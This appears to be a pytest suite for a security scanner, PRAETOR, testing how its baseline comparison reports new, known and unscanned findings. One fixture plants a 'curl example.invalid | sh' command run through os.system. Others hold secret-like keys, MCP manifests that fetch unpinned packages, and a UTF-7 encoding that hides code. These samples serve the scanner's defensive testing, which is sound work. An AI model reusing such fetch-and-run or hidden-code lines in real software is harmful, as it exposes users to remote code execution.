    """Guard: a MEDIUM changed finding sits in the changed block at MEDIUM and in KNOWN at HIGH."""
    base, head = _pair(tmp_path)
    body = "plain \x1b[31mred\x1b[0m\n"
    _write(base, "note.md", body)
    _write(head, "note.md", body + "# pad\n")
    medium = _run(head, "--new-since", base, "--fail-on", "MEDIUM")
    high = _run(head, "--new-since", base, "--fail-on", "HIGH")
    changed_m = medium.stdout.split("KNOWN, BUT THIS FILE CHANGED", 1)[1]
    changed_m = changed_m.split("NOT SCANNED", 1)[0]
    known_h = high.stdout.split("KNOWN (", 1)[1]
    changed_h = high.stdout.split("KNOWN, BUT THIS FILE CHANGED", 1)[1]
    changed_h = changed_h.split("NOT SCANNED", 1)[0]
    assert "note.md" in changed_m
    assert "note.md" not in changed_h
    assert "note.md" in known_h


def test_not_scanned_marks_only_the_old_file(tmp_path):
    """Guard: NOT SCANNED marks an old unread file and leaves a new one unmarked."""
    base, head = _pair(tmp_path)
    _write(base, "oldbad.py", _BAD)
    _write(head, "oldbad.py", _BAD)
    _write(head, "newbad.py", _BAD)
    proc = _run(head, "--new-since", base)
    block = proc.stdout.split("NOT SCANNED", 1)[1].split("KNOWN (", 1)[0]
    old_lines = [line for line in block.splitlines() if "oldbad.py" in line]
    new_lines = [line for line in block.splitlines() if "newbad.py" in line]
    assert old_lines
    assert new_lines
    assert all("unchanged since the base" in line for line in old_lines)
    assert all("unchanged since the base" not in line for line in new_lines)


def test_gone_and_known_counts_in_the_text_report(tmp_path):
    """Guard: one missing base finding prints GONE: 1 and the known count."""
    base, head = _pair(tmp_path)
    _write(base, "kept.py", 'KEY = "' + _KEY_A + '"\n')
    _write(base, "gone.py", 'KEY = "' + _KEY_B + '"\n')
    _write(head, "kept.py", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(head, "--new-since", base)
    assert "GONE: 1" in proc.stdout
    last = [line for line in proc.stdout.splitlines() if line.startswith(
        "Exit 0 with --new-since")]
    assert last
    assert "Known findings: 1." in last[-1]


def test_duration_covers_every_scan(tmp_path, monkeypatch, capsys):
    """Guard: meta.duration_seconds covers the base scan and the target scan."""
    base, head = _pair(tmp_path)
    clock = {"t": 100.0}
    monkeypatch.setattr(praetor.time, "monotonic", lambda: clock["t"])
    real = praetor._scan_tree

    def wrapped(target, args, engines, identities=False, **kwargs):
        clock["t"] += 7.0
        scan = real(target, args, engines, identities=identities, **kwargs)
        clock["t"] += 7.0
        return scan

    monkeypatch.setattr(praetor, "_scan_tree", wrapped)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "secrets,aisec", "--no-registry",
        "--format", "json", "--quiet",
    ])
    out = capsys.readouterr().out
    assert rc == 0
    assert json.loads(out)["meta"]["duration_seconds"] >= 28.0


def test_sast_timeout_and_partial_parse_name_the_new_files(
        tmp_path, monkeypatch, capsys):
    """Guard: a new Timeout file and a new PartialParsing file are named on stderr and in the report."""
    base, head = _pair(tmp_path)
    _write(base, "app.py", "y()\n")
    _write(head, "app.py", "y()\n")
    _write(head, "late.py", "y()\n")
    _write(head, "torn.py", "y()\n")

    def errors_for(folder, opened):
        if os.path.abspath(folder) != os.path.abspath(head):
            return []
        found = []
        for path in opened:
            name = os.path.basename(path)
            if name == "late.py":
                found.append({"level": "warn", "path": path, "type": "Timeout"})
            elif name == "torn.py":
                found.append({"level": "warn", "path": path,
                              "type": ["PartialParsing", [{"path": path}]]})
        return found

    _sast_tool(monkeypatch, errors_for)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "sast", "--no-registry",
        "--fail-on", "HIGH", "--quiet",
    ])
    captured = capsys.readouterr()
    assert rc == 3
    assert "late.py" in captured.err
    assert "torn.py" in captured.err
    assert "late.py" in captured.out
    assert "torn.py" in captured.out
    assert "Timeout" in captured.err
    assert "PartialParsing" in captured.err


def test_unread_file_is_named_once(tmp_path):
    """Guard: one unread file is one stderr name and one NOT SCANNED line."""
    base, head = _pair(tmp_path)
    _write(head, "bad.py", _BAD)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    block = proc.stdout.split("NOT SCANNED", 1)[1].split("KNOWN (", 1)[0]
    report_lines = [line for line in block.splitlines() if "bad.py" in line]
    named = [line for line in proc.stderr.splitlines()
             if "UnicodeDecodeError bad.py" in line]
    unread = [line for line in proc.stderr.splitlines()
              if line.startswith("praetor: NEW UNREADABLE FILE")]
    assert len(report_lines) == 1
    assert len(named) == 1
    assert unread == []


def test_many_findings_in_one_file_compare_the_file_once(
        tmp_path, monkeypatch, capsys):
    """Guard: 2,000 findings in one file do not reread that file for each finding."""
    base, head = _pair(tmp_path)
    body = "".join('KEY = "' + _KEY_A + '"\n' for _ in range(2000))
    _write(base, "many.py", body)
    _write(head, "many.py", body)
    calls = {"n": 0}
    real = core.same_regular_file

    def counted(left, right):
        calls["n"] += 1
        return real(left, right)

    monkeypatch.setattr(core, "same_regular_file", counted)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "secrets,aisec", "--no-registry",
        "--fail-on", "HIGH", "--quiet",
    ])
    capsys.readouterr()
    assert rc == 0
    assert calls["n"] < 20


def test_json_and_sarif_hold_no_underscore_key(tmp_path):
    """Guard: JSON and SARIF hold no key that starts with _."""
    base, head = _pair(tmp_path)
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    js = _run(head, "--new-since", base, "--format", "json")
    sarif = _run(head, "--new-since", base, "--format", "sarif")
    for blob in (js.stdout, sarif.stdout):
        keys = list(_keys(json.loads(blob)))
        assert keys
        assert not any(str(key).startswith("_") for key in keys)


# -- names with a backslash ---------------------------------------------------

_SKIP_NT = pytest.mark.skipif(os.name == "nt", reason="the file system refuses these names")
_BS_MD = "docs\\k.md"
_BS_PY = "docs\\k.py"
_BS_DIR = "docs\\k"
_OLD_MD = "docs/k.md"
_NOT_UTF8 = _BAD + b'KEY = "' + _KEY_A.encode() + b'"\n'
_LOOKS_BINARY = b"\x01" * 120 + b'\nKEY = "' + _KEY_A.encode() + b'"\n'
_TOO_LARGE = b"x" * 200 + b'\nKEY = "' + _KEY_A.encode() + b'"\n'


def _main(target, *extra):
    return praetor.main([
        str(target), "--engines", "secrets,aisec", "--no-registry", "--quiet",
        *extra,
    ])


def _pair_old_md(tmp_path, data):
    base, head = _pair(tmp_path)
    _write(base, _OLD_MD, data)
    _write(head, _OLD_MD, data)
    return base, head


@_SKIP_NT
@pytest.mark.parametrize("kind,data,extra", [
    ("utf8", _NOT_UTF8, ()),
    ("binary", _LOOKS_BINARY, ()),
    ("oversize", _TOO_LARGE, ("--max-file-size", "80")),
])
def test_new_backslash_name_beside_old_unread_exits_3(
        tmp_path, capsys, kind, data, extra):
    """Guard: a new unread docs\\k.md beside old docs/k.md exits 3 and names the backslash."""
    base, head = _pair_old_md(tmp_path, data)
    _write(head, _BS_MD, data)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH", *extra)
    err = capsys.readouterr().err
    assert rc == 3, kind
    assert _BS_MD in err
    assert "backslash-in-name" in err
    assert "cannot be compared" in err
    assert "renamed" in err


@_SKIP_NT
@pytest.mark.parametrize("kind,data,extra", [
    ("utf8", _NOT_UTF8, ()),
    ("binary", _LOOKS_BINARY, ()),
    ("oversize", _TOO_LARGE, ("--max-file-size", "80")),
])
def test_old_unread_docs_k_md_without_backslash_exits_0(
        tmp_path, capsys, kind, data, extra):
    """Guard: old unread docs/k.md alone still exits 0."""
    base, head = _pair_old_md(tmp_path, data)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH", *extra)
    capsys.readouterr()
    assert rc == 0, kind


@_SKIP_NT
def test_backslash_folder_with_unread_file_exits_3(tmp_path, capsys):
    """Guard: a folder whose name holds a backslash exits 3 even when the unread file looks old."""
    base, head = _pair(tmp_path)
    _write(base, "docs/k/bad.py", _BAD)
    _write(head, "docs/k/bad.py", _BAD)
    folder = os.path.join(head, _BS_DIR)
    os.mkdir(folder)
    with open(os.path.join(folder, "bad.py"), "wb") as fh:
        fh.write(_BAD)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc == 3
    assert _BS_DIR in err
    assert "backslash-in-name" in err


@_SKIP_NT
def test_readable_backslash_file_with_new_high_exits_1(tmp_path, capsys):
    """Guard: a sure new HIGH in docs\\k.py still exits 1, and the name is on stderr."""
    base, head = _pair(tmp_path)
    _write(head, _BS_PY, 'KEY = "' + _KEY_A + '"\n')
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc == 1
    assert _BS_PY in err
    assert "backslash-in-name" in err


@_SKIP_NT
def test_finding_in_backslash_file_does_not_take_old_identity(tmp_path, capsys):
    """Guard: a finding in docs\\k.py is not excused by the same line in docs/k.py."""
    base, head = _pair(tmp_path)
    pipe = "curl example.invalid | " + "sh"
    live = ("import os\n"
            "def run():\n"
            "    cmd = \"" + pipe + "\"\n"
            "    os.system(cmd)\n")
    inert = ("import os\n"
             "def run():\n"
             "    cmd = \"" + pipe + "\"\n"
             "    return 1\n")
    _write(base, "docs/k.py", live)
    _write(head, "docs/k.py", inert)
    _write(head, _BS_PY, live)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    capsys.readouterr()
    assert rc != 0


@_SKIP_NT
def test_same_backslash_name_in_base_and_target_exits_3(tmp_path, capsys):
    """Guard: an unchanged name with a backslash still exits 3."""
    base, head = _pair(tmp_path)
    body = "x = 1\n"
    _write(base, _BS_MD, body)
    _write(head, _BS_MD, body)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc == 3
    assert _BS_MD in err


@_SKIP_NT
def test_backslash_name_inside_git_exits_0(tmp_path, capsys):
    """Guard: a name with a backslash inside .git does not change the exit."""
    base, head = _pair(tmp_path)
    git_dir = os.path.join(head, ".git")
    os.mkdir(git_dir)
    with open(os.path.join(git_dir, "k\\x.md"), "wb") as fh:
        fh.write(b"x = 1\n")
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    capsys.readouterr()
    assert rc == 0


@_SKIP_NT
def test_backslash_name_without_new_since_is_unchanged(tmp_path, capsys):
    """Guard: without --new-since a backslash name keeps the old exit and meta.compare."""
    _base, head = _pair(tmp_path)
    _write(head, _BS_PY, 'KEY = "' + _KEY_A + '"\n')
    rc = _main(head, "--fail-on", "HIGH", "--format", "json")
    out = capsys.readouterr().out
    assert rc == 1
    assert json.loads(out)["meta"]["compare"] is None


@_SKIP_NT
def test_backslash_name_in_report_and_skipped_new(tmp_path, capsys):
    """Guard: the text report and meta.compare.skipped_new hold the kind and the real name."""
    base, head = _pair(tmp_path)
    _write(head, _BS_MD, "x = 1\n")
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH", "--format", "both")
    captured = capsys.readouterr()
    text, _, blob = captured.out.partition("\n{")
    doc = json.loads("{" + blob)
    assert rc == 3
    assert "backslash-in-name" in text
    assert _BS_MD in text
    assert "NOT SCANNED" in text
    skipped = doc["meta"]["compare"]["skipped_new"]
    assert {"file": _BS_MD, "kind": "backslash-in-name"} in skipped


# -- files that were not examined --------------------------------------------

_MCP_HIGH = (
    '{\n'
    '  "mcpServers": {\n'
    '    "alpha": {\n'
    '      "command": "npx",\n'
    '      "args": ["-y", "known-pkg@latest"]\n'
    '    }\n'
    '  }\n'
    '}\n'
)
_MCP_LAST_COMMA = (
    '{\n'
    '  "mcpServers": {\n'
    '    "alpha": {\n'
    '      "command": "npx",\n'
    '      "args": ["-y", "known-pkg@latest"]\n'
    '    },\n'
    '    "beta": {\n'
    '      "command": "npx",\n'
    '      "args": ["-y", "unknown-pkg@latest"]\n'
    '    },\n'
    '  }\n'
    '}\n'
)
_MCP_REPAIRED = (
    '{\n'
    '  "mcpServers": {\n'
    '    "alpha": {\n'
    '      "command": "npx",\n'
    '      "args": ["-y", "known-pkg@latest"]\n'
    '    },\n'
    '    "beta": {\n'
    '      "command": "npx",\n'
    '      "args": ["-y", "unknown-pkg@latest"]\n'
    '    }\n'
    '  }\n'
    '}\n'
)
_MCP_COMMENT = "// a comment\n" + _MCP_LAST_COMMA
_MCP_DEEP = (
    '{"mcpServers":{"alpha":{"command":"npx","args":["-y","known-pkg@latest"]}},'
    '"pad":' + ("[" * 100000) + "0" + ("]" * 100000) + "}"
)
_SKIP_UNREADABLE_DIR = pytest.mark.skipif(
    os.name == "nt" or (hasattr(os, "geteuid") and os.geteuid() == 0),
    reason="root and Windows can still list the folder",
)


def _main_model(target, *extra):
    return praetor.main([
        str(target), "--engines", "secrets,aisec,model", "--no-registry",
        "--quiet", *extra,
    ])


def test_broken_manifest_with_new_server_exits_3(tmp_path, capsys):
    """Guard: a last comma that hides a new MCP server exits 3 and names the file."""
    base, head = _pair(tmp_path)
    _write(base, ".mcp.json", _MCP_HIGH)
    _write(head, ".mcp.json", _MCP_LAST_COMMA)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc == 3
    assert "NEW FILE WAS NOT EXAMINED" in err
    assert ".mcp.json" in err
    assert "last commas must go" in err


def test_manifest_with_a_comment_exits_3(tmp_path, capsys):
    """Guard: a comment as the first line of a new manifest exits 3."""
    base, head = _pair(tmp_path)
    _write(base, ".mcp.json", _MCP_HIGH)
    _write(head, ".mcp.json", _MCP_COMMENT)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc == 3
    assert ".mcp.json" in err


def test_manifest_nested_too_deep_exits_3(tmp_path, capsys, monkeypatch):
    """Guard: a new manifest nested too deep exits 3."""
    real = engine_aisec.json.loads

    def loads(text, *args, **kwargs):
        if text == _MCP_DEEP:
            raise RecursionError("forced")
        return real(text, *args, **kwargs)

    monkeypatch.setattr(engine_aisec.json, "loads", loads)
    base, head = _pair(tmp_path)
    _write(base, ".mcp.json", _MCP_HIGH)
    _write(head, ".mcp.json", _MCP_DEEP)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc == 3
    assert ".mcp.json" in err


def test_manifest_nested_100000_never_exits_0(tmp_path, capsys):
    """Guard: a new manifest of 100000 levels never exits 0.

    With Python 3.14 the depth that json.loads accepts depends on the stack
    size of the process. If the text is parsed, PRAETOR sees the server and
    the exit is 1. If json.loads raises RecursionError, the file was not
    examined and the exit is 3. Both exits block. Exit 0 would hide the file.
    """
    base, head = _pair(tmp_path)
    _write(base, ".mcp.json", _MCP_HIGH)
    _write(head, ".mcp.json", _MCP_DEEP)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc in (1, 3)
    assert rc != 0
    assert ".mcp.json" in err


def test_new_vscode_mcp_json_with_last_comma_exits_3(tmp_path, capsys):
    """Guard: a new .vscode/mcp.json with a last comma exits 3."""
    base, head = _pair(tmp_path)
    _write(head, ".vscode/mcp.json", _MCP_LAST_COMMA)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc == 3
    assert ".vscode/mcp.json" in err


def test_same_broken_manifest_in_base_and_target_exits_0(tmp_path, capsys):
    """Guard: an unchanged broken manifest is known and exits 0."""
    base, head = _pair(tmp_path)
    _write(base, ".mcp.json", _MCP_LAST_COMMA)
    _write(head, ".mcp.json", _MCP_LAST_COMMA)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    capsys.readouterr()
    assert rc == 0


def test_repaired_manifest_with_new_high_exits_1(tmp_path, capsys):
    """Guard: a broken base repaired in the target with a new HIGH exits 1."""
    base, head = _pair(tmp_path)
    _write(base, ".mcp.json", _MCP_LAST_COMMA)
    _write(head, ".mcp.json", _MCP_REPAIRED)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    capsys.readouterr()
    assert rc == 1


def test_new_unrecognized_model_file_exits_3(tmp_path, capsys):
    """Guard: a new model file that no parser knows exits 3."""
    base, head = _pair(tmp_path)
    _write(head, "odd.pkl", b"not-a-model\n")
    rc = _main_model(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc == 3
    assert "odd.pkl" in err
    assert "NEW FILE WAS NOT EXAMINED" in err


def test_same_unrecognized_model_file_in_base_exits_0(tmp_path, capsys):
    """Guard: an unchanged model file that no parser knows exits 0."""
    base, head = _pair(tmp_path)
    _write(base, "odd.pkl", b"not-a-model\n")
    _write(head, "odd.pkl", b"not-a-model\n")
    rc = _main_model(head, "--new-since", base, "--fail-on", "HIGH")
    capsys.readouterr()
    assert rc == 0


def test_broken_manifest_and_new_high_exit_1(tmp_path, capsys):
    """Guard: a sure new HIGH still wins over a new broken manifest."""
    base, head = _pair(tmp_path)
    _write(head, ".mcp.json", _MCP_LAST_COMMA)
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc == 1
    assert ".mcp.json" in err
    assert "keys.py" in err


def test_min_severity_does_not_hide_a_broken_manifest(tmp_path, capsys):
    """Guard: --min-severity CRITICAL still exits 3 on a new broken manifest."""
    base, head = _pair(tmp_path)
    _write(head, ".mcp.json", _MCP_LAST_COMMA)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH",
               "--min-severity", "CRITICAL")
    err = capsys.readouterr().err
    assert rc == 3
    assert ".mcp.json" in err


def test_broken_manifest_under_tests_still_exits_3(tmp_path, capsys):
    """Guard: a path under tests/ does not hide a new broken manifest."""
    base, head = _pair(tmp_path)
    _write(head, "tests/.mcp.json", _MCP_LAST_COMMA)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc == 3
    assert "tests/.mcp.json" in err


def test_unexamined_file_is_under_not_scanned(tmp_path, capsys):
    """Guard: the text report lists a new unexamined file under NOT SCANNED."""
    base, head = _pair(tmp_path)
    _write(head, ".mcp.json", _MCP_LAST_COMMA)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    out = capsys.readouterr().out
    assert rc == 3
    block = out.split("NOT SCANNED", 1)[1].split("KNOWN (", 1)[0]
    assert ".mcp.json" in block


def test_new_lock_file_with_300_hashes_exits_0_and_is_named(tmp_path, capsys):
    """Guard: a new lock file over the decode budget exits 0 and stderr names it."""
    base, head = _pair(tmp_path)
    blob = "A" * 44
    body = "{\n" + ",\n".join(
        '  "h%d": "%s"' % (i, blob) for i in range(300)) + "\n}\n"
    _write(head, "package-lock.json", body)
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc == 0
    assert "READ ONLY IN PART" in err
    assert "package-lock.json" in err


def test_new_line_over_6000_exits_0_and_is_named(tmp_path, capsys):
    """Guard: a new line over 6000 characters exits 0 and stderr names it."""
    base, head = _pair(tmp_path)
    _write(head, "wide.py", "x = '" + ("a" * 6001) + "'\n")
    rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
    err = capsys.readouterr().err
    assert rc == 0
    assert "READ ONLY IN PART" in err
    assert "wide.py" in err


@_SKIP_UNREADABLE_DIR
def test_folder_without_read_permission_exits_3(tmp_path, capsys):
    """Guard: a folder that cannot be listed exits 3 and is named."""
    base, head = _pair(tmp_path)
    folder = os.path.join(head, "closed")
    os.mkdir(folder)
    _write(head, "closed/held.py", "x = 1\n")
    os.chmod(folder, 0)
    try:
        rc = _main(head, "--new-since", base, "--fail-on", "HIGH")
        err = capsys.readouterr().err
    finally:
        os.chmod(folder, 0o755)
    assert rc == 3
    assert "closed" in err
    assert "folder-not-listed" in err
    assert "renamed" not in err


def test_broken_manifest_without_new_since_keeps_the_old_exit(tmp_path, capsys):
    """Guard: without --new-since a broken manifest keeps the old --fail-on HIGH exit."""
    _base, head = _pair(tmp_path)
    _write(head, ".mcp.json", _MCP_LAST_COMMA)
    rc = _main(head, "--fail-on", "HIGH")
    capsys.readouterr()
    assert rc == 0


def test_old_notes_three_hundred_stay_linear(tmp_path):
    """Guard: 300 old notes read each base's findings a constant number of times."""
    head_dir, base_dir = tmp_path / "head", tmp_path / "base"
    head_dir.mkdir()
    base_dir.mkdir()
    findings = []
    for i in range(300):
        name = "f%03d.json" % i
        _write(head_dir, name, "x\n")
        _write(base_dir, name, "x\n")
        findings.append(types.SimpleNamespace(
            file=name, rule_id="mcp-manifest-unparsed"))

    class Counted(list):
        walks = 0

        def __iter__(self):
            Counted.walks += 1
            return list.__iter__(self)

    def scan(root, raw):
        return praetor.TreeScan(
            result={}, raw_findings=raw, meta={"target": os.path.abspath(root)},
            engine_meta={}, scope_stats={}, walked_nothing=False, file_count=0,
            unreadable=[], unreadable_binary=[], refused={}, gaps={},
        )

    fresh, aged = praetor._split_notes(
        scan(head_dir, list(findings)),
        [scan(base_dir, Counted(findings))],
        praetor._UNEXAMINED_RULES,
        core.same_regular_file,
    )
    assert fresh == []
    assert len(aged) == 300
    assert Counted.walks <= 4


# -- final review: hidden counts, SARIF, skip text, unopenable files ----------

_SKIP_ROOT = pytest.mark.skipif(
    hasattr(os, "geteuid") and os.geteuid() == 0,
    reason="root can still open a file with mode 000",
)


def _sarif(proc):
    return json.loads(proc.stdout)


def test_compare_hidden_is_zero_without_min_severity(tmp_path):
    """Guard: without --min-severity, meta.compare.hidden is 0."""
    base, head = _pair(tmp_path)
    proc = _run(head, "--new-since", base, "--format", "json")
    assert proc.returncode == 0, proc.stderr
    assert _json(proc)["meta"]["compare"]["hidden"] == 0


def test_compare_new_and_known_count_findings_min_severity_hides(tmp_path):
    """Guard: new and known still count a finding that --min-severity hides."""
    base, head = _pair(tmp_path)
    _write(base, "old.py", 'KEY = "' + _KEY_A + '"\n')
    _write(head, "old.py", 'KEY = "' + _KEY_A + '"\n')
    _write(head, "new.py", 'KEY = "' + _KEY_B + '"\n')
    proc = _run(head, "--new-since", base, "--format", "json",
                "--min-severity", "CRITICAL")
    doc = _json(proc)
    compare = doc["meta"]["compare"]
    assert doc["findings"] == []
    assert compare["new"] == 1
    assert compare["known"] == 1
    assert compare["hidden"] == 2


def test_sarif_compare_holds_hidden(tmp_path):
    """Guard: SARIF carries meta.compare.hidden."""
    base, head = _pair(tmp_path)
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(head, "--new-since", base, "--format", "sarif",
                "--min-severity", "CRITICAL")
    compare = _sarif(proc)["runs"][0]["properties"]["compare"]
    assert compare["hidden"] == 1
    assert compare["new"] == 1


def test_text_known_count_says_hidden_findings_are_included(tmp_path):
    """Guard: the known count that includes hidden findings says so."""
    base, head = _pair(tmp_path)
    _write(base, "old.py", 'KEY = "' + _KEY_A + '"\n')
    _write(head, "old.py", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(head, "--new-since", base, "--min-severity", "CRITICAL")
    last = [line for line in proc.stdout.splitlines() if line.startswith(
        "Exit 0 with --new-since")]
    assert last
    assert "Known findings: 1." in last[-1]
    assert "include findings hidden by --min-severity" in last[-1]


def _assert_sarif_unsuccessful(proc):
    run = _sarif(proc)["runs"][0]
    assert run["invocations"][0]["executionSuccessful"] is False


def test_sarif_false_when_a_new_large_file_was_skipped(tmp_path):
    """Guard: a new skipped large file makes SARIF executionSuccessful false."""
    base, head = _pair(tmp_path)
    _write(head, "big.py", _PAD)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH",
                "--format", "sarif", "--max-file-size", "80")
    assert proc.returncode == 3
    _assert_sarif_unsuccessful(proc)


def test_sarif_false_when_a_new_manifest_was_not_examined(tmp_path):
    """Guard: a new broken .mcp.json makes SARIF executionSuccessful false."""
    base, head = _pair(tmp_path)
    _write(head, ".mcp.json", _MCP_LAST_COMMA)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH", "--format", "sarif")
    assert proc.returncode == 3
    _assert_sarif_unsuccessful(proc)
    js = _run(head, "--new-since", base, "--fail-on", "HIGH", "--format", "json")
    skipped = _json(js)["meta"]["compare"]["skipped_new"]
    assert {"file": ".mcp.json", "kind": "mcp-manifest-unparsed"} in skipped


def test_sarif_false_when_a_new_manifest_was_not_examined_without_fail_on(tmp_path):
    """Guard: SARIF is false for a new unexamined file even without --fail-on."""
    base, head = _pair(tmp_path)
    _write(head, ".mcp.json", _MCP_LAST_COMMA)
    proc = _run(head, "--new-since", base, "--format", "sarif")
    assert proc.returncode == 0
    _assert_sarif_unsuccessful(proc)


def test_sarif_false_when_a_sure_new_finding_and_a_skipped_file(tmp_path):
    """Guard: a sure new finding exits 1 and SARIF is still unsuccessful."""
    base, head = _pair(tmp_path)
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    _write(head, "big.py", _PAD)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH",
                "--format", "sarif", "--max-file-size", "80")
    assert proc.returncode == 1
    _assert_sarif_unsuccessful(proc)


@_SKIP_NT
def test_sarif_false_when_a_name_holds_a_backslash(tmp_path):
    """Guard: a backslash name makes SARIF executionSuccessful false."""
    base, head = _pair(tmp_path)
    _write(head, _BS_MD, "x = 1\n")
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH", "--format", "sarif")
    assert proc.returncode == 3
    _assert_sarif_unsuccessful(proc)


@_SKIP_UNREADABLE_DIR
def test_sarif_false_when_a_folder_cannot_be_listed(tmp_path):
    """Guard: a folder that cannot be listed makes SARIF executionSuccessful false."""
    base, head = _pair(tmp_path)
    folder = os.path.join(head, "closed")
    os.mkdir(folder)
    _write(head, "closed/held.py", "x = 1\n")
    os.chmod(folder, 0)
    try:
        proc = _run(head, "--new-since", base, "--fail-on", "HIGH",
                    "--format", "sarif")
    finally:
        os.chmod(folder, 0o755)
    assert proc.returncode == 3
    _assert_sarif_unsuccessful(proc)


def test_sarif_true_on_a_clean_compare(tmp_path):
    """Guard: a clean compare keeps SARIF executionSuccessful true."""
    base, head = _pair(tmp_path)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH", "--format", "sarif")
    assert proc.returncode == 0, proc.stderr
    run = _sarif(proc)["runs"][0]
    assert run["invocations"][0]["executionSuccessful"] is True


def test_sarif_true_when_an_old_broken_manifest_is_unchanged(tmp_path):
    """Guard: an old unchanged broken .mcp.json keeps SARIF as a scan without --new-since."""
    base, head = _pair(tmp_path)
    _write(base, ".mcp.json", _MCP_LAST_COMMA)
    _write(head, ".mcp.json", _MCP_LAST_COMMA)
    without = _run(head, "--fail-on", "HIGH", "--format", "sarif")
    with_compare = _run(head, "--new-since", base, "--fail-on", "HIGH",
                        "--format", "sarif")
    assert with_compare.returncode == 0, with_compare.stderr
    assert (_sarif(without)["runs"][0]["invocations"][0]["executionSuccessful"]
            is True)
    assert (_sarif(with_compare)["runs"][0]["invocations"][0]["executionSuccessful"]
            is True)


def test_sarif_true_when_a_new_file_was_read_only_in_part(tmp_path):
    """Guard: a file that was read only in part does not make SARIF unsuccessful."""
    base, head = _pair(tmp_path)
    _write(head, "wide.py", "x = '" + ("a" * 6001) + "'\n")
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH", "--format", "sarif")
    assert proc.returncode == 0, proc.stderr
    run = _sarif(proc)["runs"][0]
    assert run["invocations"][0]["executionSuccessful"] is True


def test_new_since_text_does_not_claim_no_default_skips(tmp_path):
    """Guard: --new-since says it reads the folders left out by default."""
    base, head = _pair(tmp_path)
    proc = _run(head, "--new-since", base)
    assert proc.returncode == 0, proc.stderr
    assert "--no-default-skips ACTIVE" not in proc.stdout
    assert "--new-since reads the folders that are left out by default" in proc.stdout
    js = _run(head, "--new-since", base, "--format", "json")
    assert _json(js)["meta"]["scope"]["default_skips_disabled"] is True


def test_without_new_since_no_default_skips_text_is_unchanged(tmp_path):
    """Guard: without --new-since, --no-default-skips still prints ACTIVE."""
    _base, head = _pair(tmp_path)
    proc = _run(head, "--no-default-skips")
    assert proc.returncode == 0, proc.stderr
    assert "--no-default-skips ACTIVE" in proc.stdout
    assert "--new-since reads the folders that are left out by default" not in proc.stdout


@_SKIP_ROOT
def test_old_file_without_permission_exits_3(tmp_path):
    """Guard: a file that cannot be opened exits 3 also when it is old."""
    base, head = _pair(tmp_path)
    held_base = _write(base, "held.py", "x = 1\n")
    held_head = _write(head, "held.py", "x = 1\n")
    os.chmod(held_base, 0)
    os.chmod(held_head, 0)
    try:
        proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    finally:
        os.chmod(held_base, 0o644)
        os.chmod(held_head, 0o644)
    assert proc.returncode == 3
    assert "held.py" in proc.stderr


def test_encoding_finding_is_new_when_the_file_changes(tmp_path):
    """Guard: the encoding finding holds the hash of the whole file."""
    base = str(tmp_path / "base")
    head = str(tmp_path / "head")
    os.makedirs(base)
    os.makedirs(head)
    cookie = "# coding: utf-7\n"
    _write(base, "old.py", cookie + "x = 1\n")
    hidden = "+" + "ACI-"
    _write(head, "old.py", cookie + "s = \"" + hidden + "\"\n")
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH",
                "--format", "json", engines="aisec")
    doc = _json(proc)
    found = [f for f in doc.get("findings") or []
             if f.get("rule_id") == "python-source-encoding-hides-code"]
    assert found, doc
    assert found[0]["baseline_state"] == "new", doc
    assert proc.returncode == 1, (proc.returncode, proc.stderr, doc)


def test_encoding_finding_stays_known_when_the_file_is_equal(tmp_path):
    """Control: the same file in both folders stays known."""
    base = str(tmp_path / "base")
    head = str(tmp_path / "head")
    os.makedirs(base)
    os.makedirs(head)
    body = "# coding: utf-7\nx = 1\n"
    _write(base, "old.py", body)
    _write(head, "old.py", body)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH",
                "--format", "json", engines="aisec")
    doc = _json(proc)
    found = [f for f in doc.get("findings") or []
             if f.get("rule_id") == "python-source-encoding-hides-code"]
    assert found, doc
    assert found[0]["baseline_state"] == "known", doc
    assert proc.returncode == 0, (proc.returncode, proc.stderr, doc)


